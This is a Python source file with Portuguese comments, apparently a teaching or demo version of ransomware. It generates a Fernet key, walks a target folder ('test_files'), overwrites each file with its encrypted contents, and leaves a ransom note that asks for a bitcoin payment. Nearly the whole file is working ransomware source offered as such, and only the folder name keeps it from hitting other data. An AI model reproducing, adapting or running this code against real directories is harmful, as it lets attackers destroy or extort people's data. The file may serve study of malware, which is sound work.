from cryptography.fernet import Fernet # Criptografia e descriptografia dos dados
import os # Navegação pelas pastas do sistema

# 1 Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key() # Gera a chave
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave) # Salva em um arquivo de texto chamado chave.key

# 2 Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read() # Carrega a chave do arquivo chave.key, para ser usado mais tarde

# 3 Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave): # Recebe um arquivo para ser criptografado com a chave 
    f = Fernet(chave)
    with open(arquivo, "rb") as file: # Lê os dados do arquivo
        dados = file.read()
    dados_encriptados = f.encrypt(dados) # Encripta nossos dados
    with open(arquivo,"wb") as file: # Sobrescreve nossos dados com a criptografia
        file.write(dados_encriptados)

# 4 Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio): # Escolhe a pasta para criptografar os arquivos
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos: # Percorre todas as pastas e subpastas
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"): # Não criptografa o ransomware
                lista.append(caminho) # Cria lista com os caminhos percorridos
    return lista

# 5 Criar mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA_ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie um bitcoin para o endereço X e envie o comprovante\n")
        f.write("Após isso, enviaremos a chave para recuperar seus dados.")

# 6 Execução principal do código
def main():
    gerar_chave() # Gera chave de criptografia
    chave = carregar_chave() # Pega a chave de criptografia do arquivo criado antes(chave.key)
    arquivos = encontrar_arquivos("test_files") # Procura arquivos na pasta test_files
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave) # Criptografa arquivos na pasta
    criar_mensagem_resgate()
    print("Ransonware executado, arquivos criptografados.")

if __name__ == "__main__": # Garante que a main seja executada
    main()